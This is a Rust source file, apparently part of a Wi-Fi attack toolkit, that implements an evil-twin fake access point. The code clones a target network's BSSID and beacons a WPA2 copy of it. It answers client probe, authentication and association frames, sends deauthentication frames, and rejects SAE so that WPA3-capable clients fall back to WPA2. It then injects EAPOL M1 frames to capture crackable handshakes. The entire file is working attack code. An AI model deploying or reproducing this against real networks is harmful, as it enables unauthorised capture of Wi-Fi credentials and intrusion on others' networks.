//! FakeAP: the WPA2 twin's beacon + responder + per-client state (mechanism only,
//! no UI/log) (`campaigns/eviltwin/fake_ap.py`).
//!
//! Owns the decoy-channel interface: enters active monitor as the cloned BSSID,
//! beacons the WPA2 twin, answers probe/auth/assoc, and crafts + injects M1 with
//! a fresh per-client ANonce. It emits nothing to the UI. The campaign polls
//! [`FakeAP::stats`] for the activity log and reads the sink for the
//! crackable-handshake stop condition. Each M1 is passed to `record_m1` (the
//! campaign seeds the sink) *before* it is injected, so an immediate M2 already
//! has its donor.
//!
//! Typed differences from the baseline (plan §41.9): the beacon loop, the
//! per-client M1 resend sequence and the fire-and-forget TX batches are std
//! threads reaped on [`FakeAP::stop`] (ADR-0002, no async runtime); their waits
//! go through the [`Clock`] seam so tests drive the cadence deterministically;
//! `os.urandom(32)` becomes `wifit3_crypto::dh::os_random`; probe/auth/stray-data
//! responses are injected synchronously on the RX caller (the baseline's
//! `asyncio.create_task` batch is a single frame here, and `send_no_wait` is
//! fire-and-forget, so the RX caller is not blocked on an ACK).

use std::collections::BTreeMap;
use std::io;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex, Weak};
use std::thread::JoinHandle;
use std::time::Duration;

use wifit3_crypto::dh::os_random;
use wifit3_protocol::ap::{assoc_resp_with_beacon, auth_resp, eapol_m1};
use wifit3_protocol::deauth::build_deauth;
use wifit3_protocol::ie::iter_information_elements;
use wifit3_protocol::mac::mac_to_str;
use wifit3_protocol::packet::{Packet, PacketBody};
use wifit3_types::dot11::SAE_AKM_SUITES;
use wifit3_types::newtypes::Channel;
use wifit3_wireless::radio::RxCallback;

use super::{Cancel, Clock, SharedIface};

/// Beacon interval: 100 TU (the baseline's `_BEACON_PERIOD_S`).
const BEACON_PERIOD: Duration = Duration::from_micros(100 * 1024);
/// 24B MAC header + timestamp, interval, capability (the baseline's `_BEACON_BODY`).
const BEACON_BODY: usize = 36;
/// Beacon-only element a probe response omits (the baseline's `_ELEMID_TIM`).
const ELEMID_TIM: u8 = 5;
/// hostapd refuses a cached SAE key with this status (the baseline's constant).
const STATUS_INVALID_PMKID: u16 = 53;
/// hostapd refuses SAE auth without SAE support with this status.
const STATUS_NOT_SUPPORTED_AUTH_ALG: u16 = 13;
/// SAE authentication algorithm number.
const AUTH_ALG_SAE: u16 = 3;
/// hostapd `wpa_auth.c` first M1 retransmit delay.
const EAPOL_KEY_TIMEOUT_FIRST: Duration = Duration::from_millis(100);
/// hostapd `wpa_auth.c` subsequent M1 retransmit delay.
const EAPOL_KEY_TIMEOUT_SUBSEQ: Duration = Duration::from_secs(1);
/// hostapd `ap_config.c`: M1 sends per 4-way (replay counters 1..=4).
const WPA_PAIRWISE_UPDATE_COUNT: u64 = 4;
/// Class-3 frame from a nonassociated STA (stray-data deauth reason).
const STRAY_DEAUTH_REASON: u16 = 7;

/// How far a client has progressed through the twin's 4-way walk.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum ClientPhase {
    /// Open-system authentication answered.
    AUTHED = 1,
    /// (Re)association answered; M1 sequence armed.
    ASSOCED = 2,
    /// The client's M2 arrived (it picked the twin's PSK).
    GotM2 = 3,
}

/// The sink-seeding callback the campaign hands FakeAP: record each injected M1
/// before it goes out, so an immediate client M2 already has its donor.
pub type RecordM1 = Arc<dyn Fn(&[u8]) + Send + Sync>;

/// Per-client responder state: the phase reached and the M1 sequence's ANonce.
#[derive(Debug, Clone)]
pub struct ClientProgress {
    pub phase: ClientPhase,
    pub anonce: Vec<u8>,
    pub replay: u64,
}

/// Counters the campaign's status headlines read (the baseline's `FakeApStats`).
#[derive(Debug, Clone, Default)]
pub struct FakeApStats {
    pub probes_direct: u64,
    pub probes_wildcard: u64,
    pub auth: u64,
    pub assoc: u64,
    pub m2: u64,
    pub clients: BTreeMap<String, ClientProgress>,
}

/// One background thread FakeAP owns (the baseline's asyncio Task): a cancel token
/// plus the join handle [`FakeAP::stop`] reaps.
struct BeaconTask {
    cancel: Cancel,
    handle: Option<JoinHandle<()>>,
}

struct M1Task {
    id: u64,
    cancel: Cancel,
    handle: Option<JoinHandle<()>>,
}

/// The state an M1 resend thread carries (everything it needs without aliasing the
/// whole [`FakeAP`], so a finishing sequence never keeps the responder alive).
struct M1Context {
    iface: SharedIface,
    clock: Arc<dyn Clock>,
    record_m1: Option<RecordM1>,
    stats: Arc<Mutex<FakeApStats>>,
    m1_tasks: Arc<Mutex<BTreeMap<String, M1Task>>>,
    bssid: [u8; 6],
}

/// Lifecycle flags only [`FakeAP::start`]/[`FakeAP::stop`] touch.
#[derive(Default)]
struct Lifecycle {
    in_active_monitor: bool,
    rx_registered: bool,
    rx_id: u64,
}

/// The WPA2 twin: beacons the cloned network, answers probe/auth/assoc, and drives
/// each client's M1 sequence until an M2 (or [`FakeAP::stop`]) ends it.
pub struct FakeAP {
    iface: SharedIface,
    bssid: [u8; 6],
    ssid_bytes: Vec<u8>,
    channel: i32,
    twin_beacon: Vec<u8>,
    rx_source: Option<SharedIface>,
    record_m1: Option<RecordM1>,
    clock: Arc<dyn Clock>,
    probe_resp: Vec<u8>,
    stats: Arc<Mutex<FakeApStats>>,
    m1_tasks: Arc<Mutex<BTreeMap<String, M1Task>>>,
    lifecycle: Mutex<Lifecycle>,
    beacon: Mutex<Option<BeaconTask>>,
    next_task_id: AtomicU64,
}

impl FakeAP {
    /// Build the responder. `rx_source` is where probe/auth/assoc frames are
    /// watched (normally the same card as `iface`); `record_m1` seeds the capture
    /// sink with each injected M1 before it goes out.
    #[allow(clippy::too_many_arguments)]
    pub fn new(
        iface: SharedIface,
        bssid: [u8; 6],
        ssid_bytes: Vec<u8>,
        channel: i32,
        twin_beacon: Vec<u8>,
        rx_source: Option<SharedIface>,
        record_m1: Option<RecordM1>,
    ) -> Self {
        Self::with_clock(
            iface,
            bssid,
            ssid_bytes,
            channel,
            twin_beacon,
            rx_source,
            record_m1,
            Arc::new(super::SystemClock),
        )
    }

    /// [`FakeAP::new`] with an explicit [`Clock`] (tests inject [`super::ManualClock`]).
    #[allow(clippy::too_many_arguments)]
    pub fn with_clock(
        iface: SharedIface,
        bssid: [u8; 6],
        ssid_bytes: Vec<u8>,
        channel: i32,
        twin_beacon: Vec<u8>,
        rx_source: Option<SharedIface>,
        record_m1: Option<RecordM1>,
        clock: Arc<dyn Clock>,
    ) -> Self {
        let probe_resp = probe_resp_from(&twin_beacon);
        Self {
            iface,
            bssid,
            ssid_bytes,
            channel,
            twin_beacon,
            rx_source,
            record_m1,
            clock,
            probe_resp,
            stats: Arc::new(Mutex::new(FakeApStats::default())),
            m1_tasks: Arc::new(Mutex::new(BTreeMap::new())),
            lifecycle: Mutex::new(Lifecycle::default()),
            beacon: Mutex::new(None),
            next_task_id: AtomicU64::new(0),
        }
    }

    /// A snapshot of the responder counters (the campaign's status line reads it).
    pub fn stats(&self) -> FakeApStats {
        self.stats.lock().unwrap_or_else(|p| p.into_inner()).clone()
    }

    /// The twin's precomputed probe response (beacon fields/elements minus TIM).
    pub fn probe_response_template(&self) -> &[u8] {
        &self.probe_resp
    }

    /// Arm the twin: tune to `channel`, enter active monitor as the cloned BSSID,
    /// subscribe to RX, and start beaconing. Consumes the caller's [`Arc`] so the
    /// RX callback can hold a [`Weak`] back-reference (no reference cycle).
    pub fn start(self: Arc<Self>) -> io::Result<()> {
        let channel = Channel::new(self.channel.unsigned_abs() as u8);
        if self.iface.current_channel() != channel {
            self.iface.set_channel(channel)?;
        }
        let armed = self.iface.set_fake_mac(self.bssid, Some(self.bssid))?;
        self.lifecycle.lock().unwrap_or_else(|p| p.into_inner()).in_active_monitor =
            armed.is_some();

        if let Some(rx_source) = &self.rx_source {
            let weak: Weak<FakeAP> = Arc::downgrade(&self);
            let callback: RxCallback = Arc::new(move |pkt: Packet| {
                if let Some(responder) = weak.upgrade() {
                    responder.on_rx(&pkt);
                }
            });
            let id = rx_source.register_rx_callback(callback);
            let mut lifecycle = self.lifecycle.lock().unwrap_or_else(|p| p.into_inner());
            lifecycle.rx_registered = true;
            lifecycle.rx_id = id;
        }

        let cancel = Cancel::new();
        let beacon_cancel = cancel.clone();
        let beacon_iface = self.iface.clone();
        let beacon_frame_source = self.twin_beacon.clone();
        let beacon_clock = Arc::clone(&self.clock);
        let handle =
            std::thread::Builder::new().name("eviltwin-beacon".to_string()).spawn(move || {
                beacon_loop(beacon_iface, beacon_frame_source, beacon_clock, beacon_cancel)
            })?;
        *self.beacon.lock().unwrap_or_else(|p| p.into_inner()) =
            Some(BeaconTask { cancel, handle: Some(handle) });
        Ok(())
    }

    /// Idempotent teardown: drop the RX hook, reap the beacon and M1 threads, clear
    /// the fake MAC. Returns the first non-cancellation failure after cleanup (the
    /// baseline surfaces it post-teardown).
    pub fn stop(&self) -> Result<(), String> {
        let mut error: Option<String> = None;
        {
            let mut lifecycle = self.lifecycle.lock().unwrap_or_else(|p| p.into_inner());
            if lifecycle.rx_registered {
                lifecycle.rx_registered = false;
                if let Some(rx_source) = &self.rx_source {
                    rx_source.unregister_rx_callback(lifecycle.rx_id);
                }
            }
        }

        let m1_tasks: Vec<M1Task> = {
            let mut guard = self.m1_tasks.lock().unwrap_or_else(|p| p.into_inner());
            std::mem::take(&mut *guard).into_values().collect()
        };
        let beacon = self.beacon.lock().unwrap_or_else(|p| p.into_inner()).take();
        let mut workers: Vec<(Cancel, Option<JoinHandle<()>>)> =
            m1_tasks.into_iter().map(|task| (task.cancel, task.handle)).collect();
        if let Some(beacon) = beacon {
            workers.push((beacon.cancel, beacon.handle));
        }
        for (cancel, handle) in workers {
            cancel.cancel();
            if let Some(handle) = handle {
                let _ = handle.join();
            }
        }

        {
            let mut lifecycle = self.lifecycle.lock().unwrap_or_else(|p| p.into_inner());
            if lifecycle.in_active_monitor {
                lifecycle.in_active_monitor = false;
                if let Err(clear_error) = self.iface.clear_fake_mac() {
                    error.get_or_insert_with(|| format!("clear fake mac failed: {clear_error}"));
                }
            }
        }
        match error {
            Some(message) => Err(message),
            None => Ok(()),
        }
    }

    /// Feed one received frame to the responder (the baseline's `on_rx`). Client
    /// frames are identified by Addr2; only frames addressed to the twin BSSID
    /// (Addr1) drive auth/assoc/M2.
    pub fn on_rx(&self, pkt: &Packet) {
        let raw = pkt.base.raw.as_slice();
        if raw.len() < 24 {
            return;
        }
        let client: [u8; 6] = match raw[10..16].try_into() {
            Ok(value) => value,
            Err(_) => return,
        };
        if matches!(pkt.body, PacketBody::Eapol(_)) {
            if raw[4..10] == self.bssid {
                self.on_m2(pkt, &client);
            }
            return;
        }
        if pkt.base.type_id == 2 {
            if pkt.base.to_ds && raw[4..10] == self.bssid && !self.associated(&client) {
                self.on_stray_data(&client);
            }
            return;
        }
        if pkt.base.type_id != 0 {
            return;
        }
        let subtype = pkt.base.subtype_id;
        if subtype == 0x04 {
            self.on_probe(pkt, &client);
        } else if raw[4..10] == self.bssid {
            if subtype == 0x0b {
                self.on_auth(raw, &client);
            } else if subtype == 0x00 || subtype == 0x02 {
                self.on_assoc(pkt, &client);
            }
        }
    }

    fn associated(&self, client: &[u8; 6]) -> bool {
        let key = mac_to_str(client);
        self.stats
            .lock()
            .unwrap_or_else(|p| p.into_inner())
            .clients
            .get(&key)
            .is_some_and(|rec| rec.phase >= ClientPhase::ASSOCED)
    }

    fn on_stray_data(&self, client: &[u8; 6]) {
        let frame =
            build_deauth(client, &self.bssid, &self.bssid, STRAY_DEAUTH_REASON, false, [0, 0]);
        let _ = self.iface.send_no_wait(&frame);
    }

    fn on_probe(&self, pkt: &Packet, client: &[u8; 6]) {
        let ssid = pkt.base.ssid_bytes.as_deref().unwrap_or_default();
        {
            let mut stats = self.stats.lock().unwrap_or_else(|p| p.into_inner());
            if ssid.is_empty() {
                stats.probes_wildcard += 1;
            } else if ssid == self.ssid_bytes.as_slice() {
                stats.probes_direct += 1;
            } else {
                return;
            }
        }
        let mut frame = self.probe_resp[..4].to_vec();
        frame.extend_from_slice(client);
        frame.extend_from_slice(&self.probe_resp[10..]);
        let frame = restamp(&frame, self.clock.now_micros());
        let _ = self.iface.send_no_wait(&frame);
    }

    fn on_auth(&self, raw: &[u8], client: &[u8; 6]) {
        self.stats.lock().unwrap_or_else(|p| p.into_inner()).auth += 1;
        let key = mac_to_str(client);
        self.cancel_m1(&key);
        if raw.len() >= 26 && u16::from_le_bytes([raw[24], raw[25]]) == AUTH_ALG_SAE {
            let frame = auth_resp(&self.bssid, client, AUTH_ALG_SAE, STATUS_NOT_SUPPORTED_AUTH_ALG);
            let _ = self.iface.send_no_wait(&frame);
            return;
        }
        self.advance(&key, ClientPhase::AUTHED);
        let frame = auth_resp(&self.bssid, client, 0, 0);
        let _ = self.iface.send_no_wait(&frame);
    }

    fn on_assoc(&self, pkt: &Packet, client: &[u8; 6]) {
        self.stats.lock().unwrap_or_else(|p| p.into_inner()).assoc += 1;
        let key = mac_to_str(client);
        self.cancel_m1(&key);
        let reassoc = pkt.base.subtype_id == 0x02;
        if let PacketBody::AssocRequest { assoc_akm } = &pkt.body {
            if assoc_akm.is_some_and(|akm| SAE_AKM_SUITES.contains(&akm)) {
                let frame = assoc_resp_with_beacon(
                    &self.bssid,
                    client,
                    1,
                    self.channel,
                    STATUS_INVALID_PMKID,
                    reassoc,
                    &self.twin_beacon,
                );
                let _ = self.iface.send_no_wait(&frame);
                return;
            }
        }
        self.advance(&key, ClientPhase::ASSOCED);
        let anonce = os_random(32).unwrap_or_else(|_| vec![0u8; 32]);
        {
            let mut stats = self.stats.lock().unwrap_or_else(|p| p.into_inner());
            let rec = stats.clients.entry(key.clone()).or_insert_with(|| ClientProgress {
                phase: ClientPhase::AUTHED,
                anonce: Vec::new(),
                replay: 1,
            });
            rec.phase = ClientPhase::ASSOCED;
            rec.anonce = anonce.clone();
            rec.replay = 1;
        }
        let m1 = match eapol_m1(&self.bssid, client, &anonce, 1) {
            Ok(frame) => frame,
            Err(error) => {
                tracing::error!("FakeAP eapol_m1 failed: {error}");
                return;
            }
        };
        if let Some(record) = &self.record_m1 {
            record(&m1);
        }
        let response = assoc_resp_with_beacon(
            &self.bssid,
            client,
            1,
            self.channel,
            0,
            reassoc,
            &self.twin_beacon,
        );
        self.spawn_m1(client, &key, anonce, vec![response, m1]);
    }

    fn spawn_m1(&self, client: &[u8; 6], key: &str, anonce: Vec<u8>, first_frames: Vec<Vec<u8>>) {
        let task_id = self.next_task_id.fetch_add(1, Ordering::SeqCst);
        let cancel = Cancel::new();
        let thread_cancel = cancel.clone();
        let context = M1Context {
            iface: self.iface.clone(),
            clock: Arc::clone(&self.clock),
            record_m1: self.record_m1.clone(),
            stats: Arc::clone(&self.stats),
            m1_tasks: Arc::clone(&self.m1_tasks),
            bssid: self.bssid,
        };
        let client = *client;
        let key = key.to_string();
        let spawned =
            std::thread::Builder::new().name("eviltwin-m1".to_string()).spawn(move || {
                run_m1_sequence(context, client, key, anonce, first_frames, thread_cancel, task_id)
            });
        match spawned {
            Ok(handle) => {
                self.m1_tasks
                    .lock()
                    .unwrap_or_else(|p| p.into_inner())
                    .insert(key_of(&client), M1Task { id: task_id, cancel, handle: Some(handle) });
            }
            Err(error) => tracing::error!("FakeAP M1 thread spawn failed: {error}"),
        }
    }

    fn on_m2(&self, pkt: &Packet, client: &[u8; 6]) {
        let msg_num = match &pkt.body {
            PacketBody::Eapol(data) => data.msg_num,
            _ => return,
        };
        if msg_num != 2 {
            return;
        }
        let key = mac_to_str(client);
        self.cancel_m1(&key);
        {
            let stats = self.stats.lock().unwrap_or_else(|p| p.into_inner());
            if let Some(rec) = stats.clients.get(&key) {
                if rec.phase >= ClientPhase::GotM2 {
                    return;
                }
            }
        }
        self.stats.lock().unwrap_or_else(|p| p.into_inner()).m2 += 1;
        self.advance(&key, ClientPhase::GotM2);
    }

    fn cancel_m1(&self, key: &str) {
        let task = self.m1_tasks.lock().unwrap_or_else(|p| p.into_inner()).remove(key);
        if let Some(task) = task {
            task.cancel.cancel();
        }
    }

    fn advance(&self, key: &str, phase: ClientPhase) {
        let mut stats = self.stats.lock().unwrap_or_else(|p| p.into_inner());
        match stats.clients.get_mut(key) {
            None => {
                stats.clients.insert(
                    key.to_string(),
                    ClientProgress { phase, anonce: Vec::new(), replay: 1 },
                );
            }
            Some(rec) => {
                if phase > rec.phase {
                    rec.phase = phase;
                }
            }
        }
    }
}

fn key_of(client: &[u8; 6]) -> String {
    mac_to_str(client)
}

/// The baseline's `_restamp`: replace the timestamp field with `tsf_micros`.
fn restamp(beacon: &[u8], tsf_micros: u64) -> Vec<u8> {
    let mut out = beacon[..24.min(beacon.len())].to_vec();
    out.extend_from_slice(&tsf_micros.to_le_bytes());
    if beacon.len() > 32 {
        out.extend_from_slice(&beacon[32..]);
    }
    out
}

/// The baseline's `_probe_resp_from`: the twin beacon as a probe response (fixed
/// fields + elements minus TIM); Addr1 is zeroed, the client is spliced per probe.
fn probe_resp_from(beacon: &[u8]) -> Vec<u8> {
    let mut out = vec![0x50, 0x00];
    if beacon.len() >= 4 {
        out.extend_from_slice(&beacon[2..4]);
    } else {
        out.extend_from_slice(&[0, 0]);
    }
    out.extend_from_slice(&[0u8; 6]);
    let body_end = BEACON_BODY.min(beacon.len());
    if beacon.len() > 10 {
        out.extend_from_slice(&beacon[10..body_end]);
    }
    if beacon.len() >= BEACON_BODY {
        for (tag, _body, raw) in iter_information_elements(beacon, BEACON_BODY) {
            if tag != ELEMID_TIM {
                out.extend_from_slice(raw);
            }
        }
    }
    out
}

/// The beacon thread: send the restamped twin beacon every [`BEACON_PERIOD`],
/// logging one error per run of send failures but keeping beaconing (the
/// baseline's `_beacon_loop`).
fn beacon_loop(iface: SharedIface, twin_beacon: Vec<u8>, clock: Arc<dyn Clock>, cancel: Cancel) {
    let mut failing = false;
    while !cancel.cancelled() {
        let frame = restamp(&twin_beacon, clock.now_micros());
        match iface.send_no_wait(&frame) {
            Ok(()) => failing = false,
            Err(_) => {
                if !failing {
                    tracing::error!("FakeAP beacon send failed; still beaconing");
                }
                failing = true;
            }
        }
        if !clock.wait(&cancel, BEACON_PERIOD) {
            break;
        }
    }
}

/// The M1 resend thread: send the (re)assoc response + first M1, then resend M1
/// with the same ANonce and the next replay counter until an M2 (or stop) cancels
/// it, as hostapd does (the baseline's `_send_m1`).
fn run_m1_sequence(
    context: M1Context,
    client: [u8; 6],
    client_key: String,
    anonce: Vec<u8>,
    first_frames: Vec<Vec<u8>>,
    cancel: Cancel,
    task_id: u64,
) {
    for frame in &first_frames {
        if cancel.cancelled() {
            return;
        }
        if context.iface.send_no_wait(frame).is_err() {
            tracing::debug!("FakeAP M1 first-frame send failed");
        }
    }
    for send in 2..=WPA_PAIRWISE_UPDATE_COUNT {
        let delay = if send == 2 { EAPOL_KEY_TIMEOUT_FIRST } else { EAPOL_KEY_TIMEOUT_SUBSEQ };
        if !context.clock.wait(&cancel, delay) {
            return;
        }
        let replay = send;
        {
            let mut stats = context.stats.lock().unwrap_or_else(|p| p.into_inner());
            if let Some(rec) = stats.clients.get_mut(&client_key) {
                rec.replay = replay;
            }
        }
        let m1 = match eapol_m1(&context.bssid, &client, &anonce, replay) {
            Ok(frame) => frame,
            Err(error) => {
                tracing::error!("FakeAP M1 resend build failed: {error}");
                return;
            }
        };
        if let Some(record) = &context.record_m1 {
            record(&m1);
        }
        if context.iface.send_no_wait(&m1).is_err() {
            tracing::debug!("FakeAP M1 resend send failed");
        }
    }
    let mut tasks = context.m1_tasks.lock().unwrap_or_else(|p| p.into_inner());
    if tasks.get(&client_key).is_some_and(|task| task.id == task_id) {
        tasks.remove(&client_key);
    }
}
